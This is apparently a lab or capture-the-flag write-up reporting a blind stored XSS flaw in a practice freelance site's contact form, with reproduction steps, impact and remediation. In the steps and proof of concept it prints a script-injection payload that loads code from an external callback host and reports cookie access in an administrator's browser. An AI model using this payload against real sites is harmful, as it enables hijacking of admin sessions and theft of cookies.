## Blind XSS - Freelance Full-Stack Developer

## Description

A Blind Cross-Site Scripting (XSS) vulnerability was identified in the project inquiry form of `freelance.pwnedbox.site`. The application stores unsanitized input from the Full Name and Message fields, allowing injected JavaScript to execute when an administrator views the submitted inquiry. Execution is confirmed through callbacks received by the external XSS reporting service.

**Affected URL:** https://freelance.pwnedbox.site/index.php#contact

**HTTP Method:** POST

**Affected Parameters:** Full Name and Message

## Steps to Reproduce

1. Open https://freelance.pwnedbox.site/index.php#contact.
2. Navigate to the **Contact** section containing the project inquiry form.
3. Enter the following payload in the Full Name and Message fields:

   ```html
   '"><script src=https://xss.report/c/hakama69></script>
   ```

4. Submit the project inquiry form.
5. Wait for an administrator to access and view the submitted inquiry.
6. Check the XSS.Report dashboard for incoming callbacks.
7. Observe the callback entries generated when the stored payload executes.

## POC (Proof of Concept)

**Lab Address:** https://freelance.pwnedbox.site/

**HTTP Method:** POST

**Vulnerable Parameters:** Full Name and Message

**Payload:**
```html
'"><script src=https://xss.report/c/hakama69></script>
```

**Request Parameters:**

The payload was submitted through the Full Name and Message fields. The exact backend parameter names and raw POST request were not captured.

**Callback URL:**
```text
https://xss.report/c/hakama69
```

**Observed Result:**

The application stores the submitted inquiry containing the injected payload. When an administrator views the stored inquiry, the external JavaScript executes in the administrator's browser and generates callback entries on the XSS.Report dashboard.

The callback dashboard displayed multiple entries associated with the vulnerable administrative inquiry page. The reported indicators included:

- **Cookie:** Successful
- **Session Storage:** Unsuccessful
- **Local Storage:** Unsuccessful

These callbacks confirm JavaScript execution in the administrator's browser context. The cookie indicator suggests cookie access was available to the injected script; however, it does not independently establish that authenticated session cookies were successfully stolen or used.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/dba75b5d-8b60-4d37-ab39-1a565e621cbf" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/61d2122e-f51f-463c-b8ae-f3302baa522f" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/9bf6e546-7467-4b72-8f99-52b91e9342cb" />

## Impact

- An attacker may execute JavaScript in an administrator's browser when the stored inquiry is viewed.
- Depending on cookie protections, injected JavaScript may access sensitive browser information, including cookies that are not protected by the HttpOnly attribute.
- The vulnerability may enable phishing, administrative page manipulation, or unauthorized actions within the administrator's session, depending on application security controls.

## Remediation

1. Apply context-aware output encoding to the Full Name and Message fields before rendering stored inquiry content.
2. Sanitize user-controlled input and prevent untrusted HTML, script elements, and event-handler attributes from being executed.
3. Implement a restrictive Content Security Policy (CSP) and ensure session cookies use appropriate HttpOnly, Secure, and SameSite attributes.
